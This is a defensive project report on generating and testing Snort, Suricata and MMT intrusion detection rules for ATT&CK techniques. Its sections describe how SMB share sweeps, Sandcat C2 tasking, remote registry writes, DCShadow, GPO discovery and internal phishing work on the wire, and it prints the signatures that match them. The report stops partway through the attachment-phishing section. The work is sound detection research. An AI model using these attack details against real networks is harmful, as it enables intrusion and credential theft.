# ATT&CK US26 batch 3, re-run with the improved skills, cyberlab and MMT plugins

Issue [#91](https://github.com/montimage-projects/security-rule-generator/issues/91). This bundle repeats batch 3
(`examples/2026-12-06-attack-us26-batch3/`, same 35 captures, same technique metadata, same lab traces) after the
improvements that batch 3 led to:

- **Rule-generator skills** (montimage-projects/security-rule-generator #131–#135, branch `feat/131-135-us26-skill-gates`,
  merged here): a `Strength:` header line (signature, heuristic, threshold, presence-only, policy) and a `Constants:`
  line citing where each matched constant comes from in the tool source; look-alike benign scenarios in the default
  set, with a heuristic that alerts on its look-alike capped at PARTIAL; `test_rule.sh` with several sids per file;
  engine-limit notes with tested raw-header + flowbits fallbacks; container labels and a container cap.
- **cyberlab** (montimage-projects/cyberlab #77–#80, branch `feat/77-80-us26-batch3-labs`): four look-alike benign
  scenarios (`dns-cdn`, `rdp-tls`, `tls-nosni`, `http-exe-download`, all real tools), source-fidelity assertions
  for reimplementation labs, `cyberlab export`, automatic subnets.
- **MMT plugins** (Montimage/mmt-plugin-generator #178–#181, branch `feat/178-181-us26-plugins`): example plugins for
  SMTP, TFTP, SNMP, DCE/RPC and LDAP and a DNS-answers extension, loaded by the MMT image
  `us26-improve/mmt-plugins:dev` (MMT-Security 1.2.20 + MMT-DPI 1.10.3 + the plugins).

Twelve new blind writers (3 engines × 4 groups) wrote the rules with new ids. When the re-run was made (2026-12-06) none of the
three improvement branches was pushed. By 2026-12-11 the skill changes were merged (#136), the cyberlab changes were
merged (montimage-projects/cyberlab#81), and the plugins were in an open PR (Montimage/mmt-plugin-generator#182).

**Result: PARTIAL**, as for batch 3: lab-tested rules, false positives measured, dataset detection not scorable (6 of
110 pcaps published). **This re-run is not a blind estimate of false positives**: the look-alike scenarios and the
skill text were written after batch 3's results on the same CSE-CIC-IDS2018 benign subset (section 6, section 9).

| | MMT | Snort 3.7.3.0 | Suricata 7.0.17 |
|---|---:|---:|---:|
| Alerting rules, batch 3 → re-run | 29 → 39 (in 38 files) | 32 (+6 helpers) → 41 (+4) | 33 (+4) → 39 (+2) |
| Captures with a rule, of 35 | 28 → 29 | 29 → 26 | 29 → 27 |
| FP flows on the benign subset | 441,160 → 97 mapped (+22,740 alerts the scorer cannot map to a flow) | 165,525 → 79,582 | 100,191 → 110,056 |
| FPR per one-way flow (4,259,831 flows) | 0.1036 → 0.0000228 mapped; ≤ 0.0054 counting each unmapped alert as a flow | 0.0389 → 0.0187 | 0.0235 → 0.0258 |
| FPR without the fast-flux DNS rule | 0.0000552 → 0.0000228 | 0.0000279 → 0.0000397 | 0.0000514 → 0.0000387 |
| Rules on raw payload (MMT) | 22 of 29 → 13 of 38 files | | |

**What the improvements changed:**
- **MMT 418's 430,746 false-positive flows are gone.** No engine now ships a "no SNI + self-signed / SAN-less
  certificate" heuristic for T1573.002: the writers found no constant in the Metasploit source, and the `tls-nosni`
  and `rdp-tls` look-alikes reject that heuristic. T1573.002 is now a no-rule capture.
- **The look-alike gate caught the fast-flux rules before the evaluation.** Snort 1093620 and Suricata 1094601 each
  fired 6 times on `dns-cdn`, so the skills capped them at PARTIAL and said so. They were still shipped, and on the
  benign subset they produce 79,413 and 109,891 FP flows. The gate predicts the problem; it does not stop the rule.
- **MMT's fast-flux rule was redesigned to pass the look-alike and still fires.** Rule 658 (whole answer set replaced
  within 600 s) passes `dns-cdn` by design (its writer read the scenario first and says the 0 is not independent
  evidence). On the benign subset it raises 22,740 alerts in 188 of 204 captures. They are invisible to the per-flow
  FPR because the rule reports the answered addresses, not the DNS flow (22,740 unmapped alerts in `fp/summary.csv`).
- **Plugins replace hand-parsing.** 12 MMT rule files read plugin fields (SMTP_EXAMPLE, TFTP_EXAMPLE, SNMP_EXAMPLE,
  DCERPC_EXAMPLE, LDAP_EXAMPLE, DNS answers); 13 of 38 still parse raw payload, against 22 of 29 in batch 3.
- **Strength is now explicit:** the rule headers carry 97 `Strength:` lines (one per rule or rule group): 30 signature,
  22 heuristic, 10 threshold, 27 policy, 8 presence-only.

## How the attack works and how the rule detects it

_The rules were written blind on lab traffic: each writer was given the capture metadata (technique, protocol, tool) and
the group's Linux lab traces, never the dataset captures. Every rule is labelled with the strength of its lab evidence:
real (the actual tool or service), a reimplementation of the tool's documented wire behaviour, or crafted packets; and with its rule Strength (signature,
heuristic, threshold, presence-only or policy). This section condenses the rule headers and the writers' notes; the full
per-engine text, lab counts and sources are in rulegen/{mmt,snort,suricata}-G{1,2,3,4}.md._

### Rules 600, 1093401 and 1094401 — T1039 Data from Network Shared Drive (smbclient recurse and mget over SMB2)

**Attack.** After mapping a file share (net use, smbclient), the adversary lists it and then opens, reads and closes
each file of interest in turn, pulling the data to a staging host before exfiltration. The lab trace is real tool
traffic: smbclient runs "recurse ON; mget *" against a share of a real Samba 4.19.5 AD DC and reads five decoy files in
about 2 ms. Each file costs one CREATE/READ/CLOSE sequence on the wire.

**Signal.** All three engines count files per client, because one interactive open touches one file and a sweep touches
many. MMT 600: SMB2 READ requests, client to server, naming at least 4 distinct FileIds from one client to one server in
10 s, on trees that are not named-pipe shares. Snort 1093401: SMB2 CREATE requests to TCP 445 that open an existing
non-directory file with the generic read mask 0x00120089, more than 4 from one source in 60 s; READs were rejected
because the WINREG traces carry 11 and 28 pipe READs. Suricata 1094401: files that its SMB parser tracks (file reads on
a disk share, never named-pipe RPC), 5 or more delivered to one client in 60 s. The signal is distinctive only by
volume, not by content.

**Rule logic.** MMT 600 (Strength: threshold) is a DPI workaround: mmt-dpi 1.10.3 extracts no smb.* attribute on these
traces, so one COMPUTE event calls an embedded function on tcp.p_payload that walks the SMB2 message and its compound
chain, learns pipe trees from TREE_CONNECT responses with ShareType PIPE, and adds each READ FileId to a per-(client,
server) tumbling 10 s window, firing on the 4th distinct FileId; event 2 adds the addresses. Iteration 1 alerted on
winreg-query and batch-2 psexec (pipe reads), which the pipe-tree exclusion fixed. Constants: SMB2 ProtocolId, READ
command, flags, READ layout, TreeId and ShareType PIPE from impacket smb3structs.py and MS-SMB2; the 4-files-in-10-s
threshold is lab-only (below the lab sweep, above a single get), overridable by environment variables. Snort 1093401
(Strength: threshold): `flow:to_server,established,only_stream`, `|FE|SMB` at offset 4, CREATE opcode, StructureSize,
access mask, FILE_OPEN disposition and a `byte_test` on the non-directory option, then `detection_filter:track
by_src,count 8,seconds 60`. Snort 3.7.3.0 counts each matching open twice (measured), so count 8 means "more than 4
opens". Constants: SMB2 opcode, field offsets, access mask and flags from Samba 4.19.5 smb2_constants.h,
smb_constants.h, security.idl and smb2cli_create.c; the 4-opens-per-60-s threshold is lab-only, chosen by reasoning.
Suricata 1094401 (Strength: threshold): `alert smb`, `flow:established,to_client`, `file.name; bsize:>0`,
`detection_filter:track by_dst, count 4, seconds 60` (alert from the 5th file). Constants: the 5-files-in-60-s floor is
lab-only, a writer's choice that equals the lab sweep size; the detection_filter semantics come from the Suricata 7.0.17
user guide.

**Look-alikes.** Folder copies, Explorer previews, roaming profiles and folder redirection, software deployment from a
share, GP processing reading several SYSVOL files, backup and sync agents: all read many files and none of the rules
tells them apart; the writers class them as triage or hunting signals (MMT estimates hundreds to thousands of windows
per day on a file server, Suricata many alerts per hour). In the lab every rule gave 0 on the one-file benign copy,
normal domain activity, the GPT.INI read, the WINREG and PsExec pipe traffic and the 12 default scenarios (the smb
scenario ran as an extra, 0). Suricata notes that the one-file benign copy fails its CREATE
(STATUS_OBJECT_NAME_NOT_FOUND), so benign.pcap's single read is its one-file negative.

**Evasions.** All three miss a slow sweep under their thresholds and SMB 3 encryption (transform header). MMT 600 and
Snort 1093401 also miss SMB1; Suricata notes that pulling one server-side archive, or using WebDAV or RDP drive
redirection, avoids 1094401. MMT 600 misses pipelined READs that are neither first in a segment nor in a compound chain,
and captures that start after the TREE_CONNECT; Snort 1093401 misses another access mask (FILE_READ_DATA only,
MAXIMUM_ALLOWED) and CREATEs that are not at the start of the reassembled segment. File names are never judged.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1039/ — collecting files from network shares (net use, cmd)
- Detection: https://attack.mitre.org/techniques/T1039/ — DET0410 AN1146: unusual copying of files from mounted CIFS/SMB drives followed by large transfer

**References.**
- ATT&CK: T1039 https://attack.mitre.org/techniques/T1039/ — Data from Network Shared Drive
- CAPEC: CAPEC-639 https://capec.mitre.org/data/definitions/639.html — Probe System Files (mapped to T1039 in the CAPEC STIX bundle)
- CVE: none found — searched: attack.mitre.org T1039, cve.org (normal SMB file access, no vulnerability)

### Rules 601, 606, 1093405, 1093406, 1094410, 1094412 and 1094411 — T1087.002 Account Discovery: Domain Account (Caldera Sandcat C2 over HTTP)

**Attack.** Caldera tasks a Sandcat agent with "net user /domain". The agent beacons to the C2 with HTTP POSTs to
/beacon whose body is base64 of its JSON profile; the C2 answers with base64 JSON instructions whose command field is
itself base64; the agent runs the command and returns the domain account list in the next beacon. The lab trace is a
reimplementation of the Sandcat HTTP contract at commit 1a688193, not a live Caldera server and agent. The rules detect
the C2 channel and its tasking, not the net.exe queries themselves (SAMR or LDAP on the victim side).

**Signal.** HTTP, agent to C2 unless stated. MMT 601 and Suricata 1094410: POST to the URI exactly "/beacon" with
Sandcat's compiled-in default User-Agent (Chrome 60 on Windows 10, a 2017 browser string). MMT 606 and Snort 1093405:
POST to "/beacon" whose body starts "eyJ" (base64 of {"), independent of the User-Agent. Snort 1093406 and Suricata
1094411: the C2's response on a /beacon flow, base64-decoded, holds the base64 of "net user /domai" (Snort) or a command
whose base64 starts with "net user" or "net group" (Suricata): the domain-account-discovery tasking itself. Distinctive
because the fixed API path, the old UA on a POST and base64-in-base64 tasking are Sandcat's contract and no browser
produces them.

**Rule logic.** MMT 601 (Strength: signature): one COMPUTE event with http.method POST, http.uri "/beacon" and an exact
http.user_agent match; event 2 adds addresses. MMT 606 (Strength: heuristic): event 1 the POST /beacon request, then
within 5 s a packet on the same connection whose tcp.p_payload starts "eyJ" and is base64 text. Snort 1093405 (Strength:
signature): `http_method` POST, `http_uri` "/beacon" with `bufferlen:7`, `http_client_body` "eyJ" depth 3, and it sets
flowbit us26_g1.sandcat_beacon; 1093406 (Strength: signature, same file): `to_client`, `flowbits:isset`, `file_data`
"eyJ", `base64_decode; base64_data`, content "bmV0IHVzZXIgL2RvbWFp". Suricata 1094410 (Strength: signature):
`http.method` POST, `http.uri` "/beacon" `bsize:7`, full `http.user_agent` with `bsize:115`; helper 1094412 (noalert,
same file, Strength: signature) sets srg.b3r.g1.sandcat on POST /beacon; 1094411 (Strength: signature) takes `file.data`
starting "eyJ", decodes up to 65535 bytes and matches "command" plus a pcre for the base64 of net user or net group.
Constants: "/beacon", the POST, the base64 JSON body and the User-Agent from Sandcat api.go and sandcat.go at commit
1a688193, the base64 command field from execute.go, "net user /domain" from the stockpile ability file; MMT 606's "eyJ"
prefix is marked lab-only (the base64 of {"). Lab: 5 beacon alerts each for 601, 606, 1093405 and 1094410; 1 tasking
alert each for 1093406 and 1094411.

**Look-alikes.** Analytics endpoints named /beacon (navigator.sendBeacon) receive POSTs, but with plain JSON or form
bodies and modern browser UAs; MMT estimates a handful of flows per month for 606 in a large network. No benign trace
fired any rule (http-browse, http-exe-download, browser-cdn-burst, loic http and all gated sets: 0). ET Open 2043217
(Sandcat POST with a Go-http-client UA) gave 0 on the lab beacon, as Suricata measured.

**Evasions.** An operator-set User-Agent defeats 601 and 1094410 but not the body or tasking rules: another group's
Caldera trace with a Go-http-client UA gave 601 0 alerts and 606 2 (informational; 606 was written after seeing that
trace). HTTPS, or another contact (TCP, UDP, DNS, websocket), defeats every rule. 606 misses a body sent in the same
segment as the headers. Obfuscated or differently worded commands (cmd /c net user, net1, Get-ADUser) defeat 1093406 and
1094411, and Suricata decodes only the first 64 KB of a response. All miss a C2 that does not use /beacon.

**Sources.**
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/contact/api.go — Sandcat HTTP contact: "/beacon", base64 JSON POST body and response, User-Agent header
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/sandcat.go — Sandcat default User-Agent
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/execute/execute.go — base64 command field
- Attack: https://raw.githubusercontent.com/mitre/stockpile/996ec41cd1c5d1c7cc09e620fc55dabe5aefd9cc/data/abilities/discovery/c7ec57cd-933e-42b6-99a4-e852a9e57a33.yml — stockpile Domain Account Discovery ability, net user /domain
- Attack: https://attack.mitre.org/techniques/T1087/002/ — listing domain accounts with net user /domain
- Detection: https://attack.mitre.org/techniques/T1087/002/ — DET0129 AN0363: domain account enumeration using net.exe from non-admin endpoints (host-side; no network detection source found by the MMT writer)

**References.**
- ATT&CK: T1087.002 https://attack.mitre.org/techniques/T1087/002/ — Account Discovery: Domain Account
- CAPEC: CAPEC-575 https://capec.mitre.org/data/definitions/575.html — Account Footprinting (mapped via parent T1087)
- CVE: none found — searched: attack.mitre.org T1087.002, cve.org, mitre/sandcat sources (no vulnerability involved)

### Rules 602, 1093411, 1093410, 1094420 and 1094421 — T1112 Modify Registry (remote registry writes over MS-RRP on the winreg pipe, impacket reg add)

**Attack.** With admin credentials the adversary runs reg add \\host\... or impacket reg against a remote host: the
client opens the \winreg named pipe over SMB2, binds the MS-RRP interface, opens a hive and calls BaseRegCreateKey and
BaseRegSetValue (or deletes keys and values) to change configuration for persistence, defence evasion or lateral
movement. The lab trace is real tool traffic: impacket 0.12.0 reg add against a Samba 4.19.5 DC (winreg-modify), with a
real impacket reg query as the read-only counterpart (winreg-query).

**Signal.** DCE/RPC over the SMB2 winreg pipe, client to server: a request PDU on a context bound to MS-RRP
338cd001-2244-31f1-aaaa-900038001003 with a write opnum. MMT 602 accepts 6 BaseRegCreateKey, 7 BaseRegDeleteKey, 8
BaseRegDeleteValue, 22 BaseRegSetValue and 35 BaseRegDeleteKeyEx, read from the DCERPC_EXAMPLE plugin's typed fields.
Snort 1093410 keys on opnum 22 only. Suricata 1094420 keys on opnum 22 and 1094421 on opnums 6 to 8. Distinctive because
remote registry reads use other opnums (OpenKey 15, EnumKey 9, EnumValue 10, QueryValue 17), so every alert is a remote
write.

**Rule logic.** MMT 602 (Strength: policy): one COMPUTE event on DCERPC_EXAMPLE with ptype 0 (request; keeps the
plugin's copy of the opnum on responses from doubling alerts), the MS-RRP interface_uuid and opnum in {6, 7, 8, 22, 35};
event 2 adds addresses; 2 alerts on the lab trace (CreateKey and SetValue). Constants: UUID and all five opnums from
impacket rrp.py. Snort's `dce_iface`/`dce_opnum` never fired on the lab's SetValue request, so the Snort pair is a
byte-match workaround: helper 1093411 (`flowbits:noalert`; the file's Strength: policy) matches the bind `|05 00 0b|`
followed by the little-endian UUID and sets us26_g1.winreg_bound; 1093410 (Strength: policy) requires that flowbit, the
request header `|05 00 00|`, little-endian drep and `|16 00|` at header offset 22; 1 alert. CreateKey was left out
because svcctl's opnum 6 rides the same TCP flow in impacket sessions and a flow-level flowbit cannot tell the pipes
apart. Constants: UUID and opnum 22 from Samba 4.19.5 winreg.idl and impacket rrp.py, header layout from the DCE 1.1 RPC
specification. Suricata 1094420 and 1094421 (both Strength: policy): `alert smb`, `flow:established,to_server`,
`dcerpc.iface` the MS-RRP UUID, `dcerpc.opnum:22` and `dcerpc.opnum:6-8`; its SMB parser tracks the bind on the pipe; 1
alert each. Constants: UUID and opnums 6, 7, 8 and 22 from impacket 0.12.0 rrp.py. No constant in this capture is
lab-only.

**Look-alikes.** Legitimate remote administration writes the registry the same way (admins running reg add \\host, GPO
tooling, SCCM and inventory agents): all three are policy rules, and every alert is a real remote write to review. The
read-only winreg-query trace, PsExec's svcctl traffic, the smb scenario and every other negative gave 0 for every rule.
Snort notes that after a winreg bind any opnum-22 request on another pipe of the same SMB connection would match; no
trace tests that.

**Evasions.** SMB 3 encryption hides the pipe from all three. WMI StdRegProv over DCOM, PowerShell remoting or a
scheduled task change the registry without MS-RRP. Snort 1093410 misses CreateKey, DeleteKey and DeleteValue and
big-endian drep; Suricata misses BaseRegSetKeySecurity (21), RestoreKey (19) and LoadKey (13) and DeleteKeyEx (35); MMT
misses an RPC context the plugin did not see bound. Opnums 7, 8 and 35 are untested in every engine (only 6 and 22 are
in the trace).

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1112/ — reg used for local or remote registry modification; needs the Remote Registry service and admin shares
- Attack: https://raw.githubusercontent.com/fortra/impacket/impacket_0_12_0/impacket/dcerpc/v5/rrp.py — MS-RRP interface UUID and opnums
- Attack: https://raw.githubusercontent.com/samba-team/samba/samba-4.19.5/librpc/idl/winreg.idl — winreg interface UUID and winreg_SetValue as function 0x16
- Detection: https://attack.mitre.org/techniques/T1112/ — DET0280 AN0781: abnormal registry modifications via CLI or direct API calls

**References.**
- ATT&CK: T1112 https://attack.mitre.org/techniques/T1112/ — Modify Registry
- CAPEC: CAPEC-203 https://capec.mitre.org/data/definitions/203.html — Manipulate Registry Information
- CVE: none found — searched: attack.mitre.org T1112, cve.org (remote registry writes with valid credentials exploit no vulnerability)

### Rules 603, 604, 1093416, 1093415, 1094431 and 1094430 — T1207 Rogue Domain Controller (mimikatz DCShadow, DRSUAPI and LDAP, reimplemented)

**Attack.** mimikatz lsadump::dcshadow registers the attacking host as a domain controller: it adds a server object
under CN=Servers in the Configuration partition over LDAP, creates its nTDSDSA object with IDL_DRSAddEntry, then calls
IDL_DRSReplicaAdd on the real DC so that the DC pulls the attacker's changes from the rogue one, and finally removes the
registration. The lab trace (dcshadow) is a reimplementation of mimikatz's wire calls against Samba 4.19.5, which
refuses them. It differs from the tool in one point: it also adds the NTDS Settings object by LDAP, where mimikatz uses
DRSAddEntry; Snort and Suricata dropped that LDAP marker because the source disagrees with the lab.

**Signal.** MMT 603, Snort 1093415 and Suricata 1094430: DCE/RPC over TCP (dynamic endpoint-mapper port), client to
server, a request with opnum 5 (IDL_DRSReplicaAdd) on a connection bound to DRSUAPI
e3514235-4b06-11d1-ab04-00c04fc2dcd2; Suricata also accepts opnum 17 (IDL_DRSAddEntry). MMT 603 reads the fields from
the DCERPC_EXAMPLE plugin. MMT 604: an LDAP addRequest whose DN holds ",CN=Servers,", read from the LDAP_EXAMPLE plugin.
Distinctive because adding a replica link or a server object is a topology change made only by DCs, DC promotion or
repadmin, never by a workstation, and the opnum stays in the clear header even when the stub is sealed.

**Rule logic.** MMT 603 (Strength: policy): one COMPUTE event, ptype 0, the DRSUAPI uuid, opnum 5; event 2 adds
addresses. Constants: UUID from impacket drsuapi.py, opnum 5 from MS-DRSR, the call from mimikatz kuhl_m_lsadump_dc.c.
MMT 604 (Strength: policy): one COMPUTE event, LDAP operation 8 (add) and a case-insensitive search for ",cn=servers,"
in the object DN. Constants: the server-object add from mimikatz, addRequest tag from RFC 4511; ",CN=Servers," is marked
lab-only (the standard server-container suffix). 604 gave 2 alerts, one of them on the lab's LDAP NTDS Settings add, a
lab artefact. Snort and Suricata use byte-match workarounds, because Snort's `dce_iface`/`dce_opnum` never fired on the
DRSUAPI requests and Suricata 7.0.17's dcerpc parser logs no request after NTLM AUTH3 here. Snort helper 1093416
(`flowbits:noalert`; the file's Strength: policy) sets us26_g1.drsuapi_bound on a bind `|05 00 0b|` carrying the
little-endian UUID; 1093415 (Strength: policy) requires it, `|05 00 00|` at depth 3, little-endian drep at offset 4 and
`|05 00|` at offset 22. Suricata helper 1094431 (noalert; the file's Strength: policy) sets srg.b3r.g1.drsuapi on a bind
or alter_context with the UUID; 1094430 (Strength: policy) requires it plus the request header and a pcre for opnum 5 or
0x11 at offset 22. Constants for both: UUID and opnums from Samba drsuapi.idl, the call from mimikatz, header layout
from the DCE 1.1 RPC specification; none is lab-only. Each fired once (DsReplicaAdd); the opnum-17 branch is untested.
Following the skill's DRSUAPI fallback, Suricata's pair has the same shape as its reference example.

**Look-alikes.** Real DCs adding replication partners (KCC, repadmin /add, DC promotion) send the same calls and create
the same objects; all rules are policy rules to allow-list known DC pairs and promotion windows. Batch-2 DCSync traffic
(DRSGetNCChanges, opnum 3), normal LDAP binds and searches and every default scenario gave 0 for every rule. Suricata
notes that another interface's opnum 5 or 17 on a connection that earlier bound DRSUAPI would also fire.

**Evasions.** Reusing an existing or inactive DC registration (no server add, no DRSReplicaAdd), DRSUAPI over the \lsass
SMB pipe or RPC over HTTP, LDAP signing and sealing (604 then reads nothing), big-endian drep or a request that does not
start a TCP segment (Snort and Suricata). IDL_DRSAddEntry is not covered by MMT or Snort, and IDL_DRSReplicaDel by none.

**Sources.**
- Attack: https://raw.githubusercontent.com/gentilkiwi/mimikatz/893aecdeceb448646dab68439e9e58238c777f6b/mimikatz/modules/lsadump/kuhl_m_lsadump_dc.c — mimikatz DCShadow: LDAP add of the server object, nTDSDSA via IDL_DRSAddEntry, IDL_DRSReplicaAdd with DRS_WRIT_REP
- Attack: https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/7219df91-4eea-494f-88e3-780d40d2d559 — MS-DRSR IDL_DRSReplicaAdd (Opnum 5)
- Attack: https://attack.mitre.org/techniques/T1207/ — registering a rogue DC (server and nTDSDSA objects) and replicating changes
- Detection: https://attack.mitre.org/techniques/T1207/ — DET0276 AN0770: creation of server and nTDSDSA objects in the Configuration partition; DrsAddEntry, DrsReplicaAdd and GetNCChanges from non-DC hosts

**References.**
- ATT&CK: T1207 https://attack.mitre.org/techniques/T1207/ — Rogue Domain Controller
- CAPEC: none found — searched: CAPEC STIX bundle mapping for T1207, attack.mitre.org T1207 page
- CVE: none found — searched: attack.mitre.org T1207, cve.org (DCShadow abuses legitimate replication with admin rights)

### Rules 605, 1093420 and 1094440 — T1615 Group Policy Discovery (Get-GPO and Get-DomainGPO LDAP search, reimplemented with ldapsearch)

**Attack.** The adversary runs Get-GPO -All, PowerView Get-DomainGPO or samba-tool gpo listall: the tool asks a DC over
LDAP for every groupPolicyContainer object (name, display name, gPCFileSysPath), then reads GPT.INI and policy files
from SYSVOL to learn security settings and privilege-escalation paths. The lab trace (gpo-discovery) is a
reimplementation: real ldapsearch and smbclient against Samba 4.19.5 reproduce the PowerShell tool's LDAP search and
SYSVOL read; no PowerShell ran. The MMT writer added two crafted traces for its payload branch. The capture's protocol
column says TCP; the MMT and Snort writers state they read it as this LDAP search, and all three rules key on LDAP.

**Signal.** LDAP over TCP, client to server: a searchRequest for groupPolicyContainer objects. MMT 605: scope
singleLevel or wholeSubtree, and either a base DN starting "CN=Policies,CN=System," or a filter naming
groupPolicyContainer; the operation, scope and base DN come from the LDAP_EXAMPLE plugin, the filter text from the TCP
payload (the plugin's filter field is binary). Snort 1093420: the equality value "groupPolicyContainer" inside a
searchRequest (BER [APPLICATION 3]) on TCP 389 or 3268. Suricata 1094440: an equality filter item (BER [3]) on
objectClass or objectCategory with that value, on the same ports. Distinctive because it lists every GPO at once; the
Windows Group Policy client asks for its GPOs by distinguishedName, not by class. The SYSVOL GPT.INI read was rejected
by all three: every domain member makes it.

**Rule logic.** MMT 605 (Strength: heuristic): one COMPUTE event on LDAP_EXAMPLE (operation 3, scope at least 1) and an
embedded function that tests the base-DN prefix or scans up to 4096 payload bytes, case-insensitively, for
"grouppolicycontainer"; event 2 adds addresses. Constants: "groupPolicyContainer" from PowerView.ps1 and Samba gpo.py,
"CN=Policies,CN=System" from Samba gpo.py, the searchRequest tag and scope values from RFC 4511; none is lab-only. Snort
1093420 (Strength: presence-only): `alert tcp any any -> any [389,3268]`, `flow:to_server,established`, `content:"|04
14|groupPolicyContainer",nocase` and a pcre anchored at the LDAPMessage start requiring SEQUENCE, messageID and the 0x63
tag, so GPO add or modify requests do not match. Constants: the value from PowerView and Samba gpo.py, the length prefix
and tags from RFC 4511. Suricata 1094440 (Strength: heuristic): raw `alert tcp` (Suricata 7 has no LDAP parser),
`flow:established,to_server`, `content:"groupPolicyContainer"; nocase; fast_pattern` and a pcre for `\xa3` followed by
objectClass or objectCategory and the 20-byte value. Constants: the PowerView filter, RFC 4511 tags, and MS-GPOL for the
client's by-DN search. Each rule fired once on gpo-discovery; MMT 605 also fired once on the crafted PowerView-style
subtree search and gave 0 on a crafted base-scope read of one GPO DN.

**Look-alikes.** GPMC, RSAT Get-GPO -All, samba-tool gpo listall and AD audit, backup or inventory tools send the same
search; none of the rules tells them apart, and the writers estimate a few to tens of searches a day per admin host.
Ordinary client policy processing reads GPOs by DN and is not expected to match (not tested on a Windows client). Normal
LDAP user lookups, root-DSE reads, the SYSVOL read and the 12 default scenarios gave 0 for every rule.

**Evasions.** LDAP signing and sealing (the Windows default with Kerberos) or LDAPS hides the filter from all three, so
on a real domain the real Get-DomainGPO traffic is often invisible. All three miss gpresult on the host and reading
SYSVOL directly without LDAP. Snort 1093420 and Suricata 1094440 miss a substring filter (groupPolicy*) or a filter on
another attribute or the objectCategory schema DN, though MMT 605 still catches a subtree search based at CN=Policies
whatever the filter; all three miss a base-scope search per known GPO. Snort names ADWS (Get-GPO through the AD web
service on its own port) as an evasion, Suricata LDAP on a non-standard port, and MMT a filter split across segments.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1615/ — gpresult, Get-DomainGPO, SYSVOL Policies path
- Attack: https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/d943001a7defb5e0d1657085a77a0e78609be58f/Recon/PowerView.ps1 — Get-DomainGPO filter (objectCategory=groupPolicyContainer)
- Attack: https://raw.githubusercontent.com/samba-team/samba/8ae9391aa5b984b89a8de4e3527b99f1d7093d77/python/samba/netcmd/gpo.py — samba-tool gpo listall: base CN=Policies,CN=System, filter (objectClass=groupPolicyContainer)
- Detection: https://attack.mitre.org/techniques/T1615/ — DET0055 AN0152: abnormal LDAP queries targeting groupPolicyContainer objects

**References.**
- ATT&CK: T1615 https://attack.mitre.org/techniques/T1615/ — Group Policy Discovery
- CAPEC: CAPEC-576 https://capec.mitre.org/data/definitions/576.html — Group Permission Footprinting
- CVE: none found — searched: attack.mitre.org T1615, cve.org (GPO enumeration is a normal authenticated read)

### Rules 615, 1093450 and 1094450 — T1534 Internal Spearphishing (swaks through Postfix SMTP, internal-phish lab)

**Attack.** An adversary who already controls one internal mailbox sends a lure from it to a colleague through the
organisation's own mail server, so the message carries the trust of an internal sender. In the lab mallory@lab.test
sends alice@lab.test a "verify your mailbox now" message with a link to http://198.51.100.20/owa/login, a
credential-harvest page. The trace is real tool traffic (swaks through Postfix 3.7.11); the dataset names GUI mail
clients (MailEnabler, Thunderbird), which the MMT writer judged to produce the same SMTP.

**Signal.** SMTP, client to server, the message text after DATA. MMT 615 reads the SMTP_EXAMPLE plugin fields: MAIL FROM
and RCPT TO of one session share a domain, and the message content holds an http(s) URL whose host is a dotted IPv4
literal. Snort 1093450 and Suricata 1094450 need the IPv4-literal URL plus a login-page word in its path (login, logon,
signin, owa, verify, password; Suricata also sign-in). Distinctive because colleagues link to named intranet or SaaS
hosts, while a harvest page parked on a raw IP is a phishing-kit shape (the UCI phishing-websites feature
having_ip_address).

**Rule logic.** MMT 615 (heuristic): one THEN chain, window 300 s; event 1 MAIL FROM with a mailbox, event 2 RCPT TO in
the same TCP session (ip.src and tcp.src_port back-referenced) with the sender's domain, event 3 a content segment
(SMTP_EXAMPLE.in_data == 1) of the same session where a bounded scan of tcp.p_payload finds the IP URL. Constants: the
IPv4address host form from RFC 3986 and the IP-URL feature from the UCI dataset; the same-domain condition is lab-only
(the T1534 definition of internal mail). Snort 1093450 (heuristic): tcp to ports 25 and 587, flow to_server, content
"http" nocase and a PCRE for an IP-literal URL with a login word; the IP-literal host comes from ATT&CK T1566.002, the
path words are lab-only. Snort cannot check that both parties are internal unless HOME_NET is set, so the rule also
covers inbound mail. Suricata 1094450 (heuristic): alert smtp, flow to_server, raw stream content "http" and a PCRE of
the same shape, because Suricata 7.0.17 file.data did not expose this non-MIME body (0 alerts in iteration 1); both the
URL shape and the path words are lab-only generic constants. Each engine: 1 alert on internal-phish.

**Look-alikes.** Internal notifications that link to a device by IP (printers, NAS, routers, monitoring consoles at
http://10.x.y.z/login) match and no rule tells them apart; the writers estimate a few a week or month, mostly from IT.
Mail between different domains (MMT only), mail without links and links to named hosts do not match. All three rules
gave 0 alerts on benign-mail, the 12 default benign scenarios and the extra negatives (89 traces for MMT, batch-2 real
traces for Snort and Suricata).

**Evasions.** All three miss a host name instead of an IP (a look-alike or compromised domain), URL shorteners,
HTML-entity, quoted-printable or base64 encoding of the URL, a link inside an attachment, STARTTLS or port 465, and
links sent over chat or webmail instead of SMTP. Snort and Suricata miss a path without the login words; MMT misses an
external spoof from another domain and can miss a URL split across two TCP segments. The MMT writer notes that the
raw-IP link may be an artefact of a lab without DNS, so a real internal phish with a host-name link is missed by every
engine.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1534/ — internal spearphishing from a compromised account, links to sites that mimic login interfaces
- Attack: https://attack.mitre.org/techniques/T1566/002/ — spearphishing link; obfuscated URL hostnames (integer or hexadecimal formats)
- Detection: https://archive.ics.uci.edu/dataset/327/phishing+websites — the UCI phishing-websites dataset lists having_ip_address as a phishing URL feature; no IDS rule found in ET Open (Snort and Suricata writers)

**References.**
- ATT&CK: T1534 https://attack.mitre.org/techniques/T1534/ — Internal Spearphishing; T1566.002 https://attack.mitre.org/techniques/T1566/002/ — Phishing: Spearphishing Link
- CAPEC: CAPEC-163 https://capec.mitre.org/data/definitions/163.html — Spear Phishing
- CVE: none found — searched: the ATT&CK technique pages fetched by the writers (social engineering, no vulnerability)

### Rules 616, 1093455, 1093456, 1094455 and 1094456 — T1566.001 Phishing: Spearphishing Attachment (macro-enabled .docm sent with swaks over SMTP)

**Attack.** The adversary emails the victim a message with a malicious attachment and a pretext, here an overdue invoice
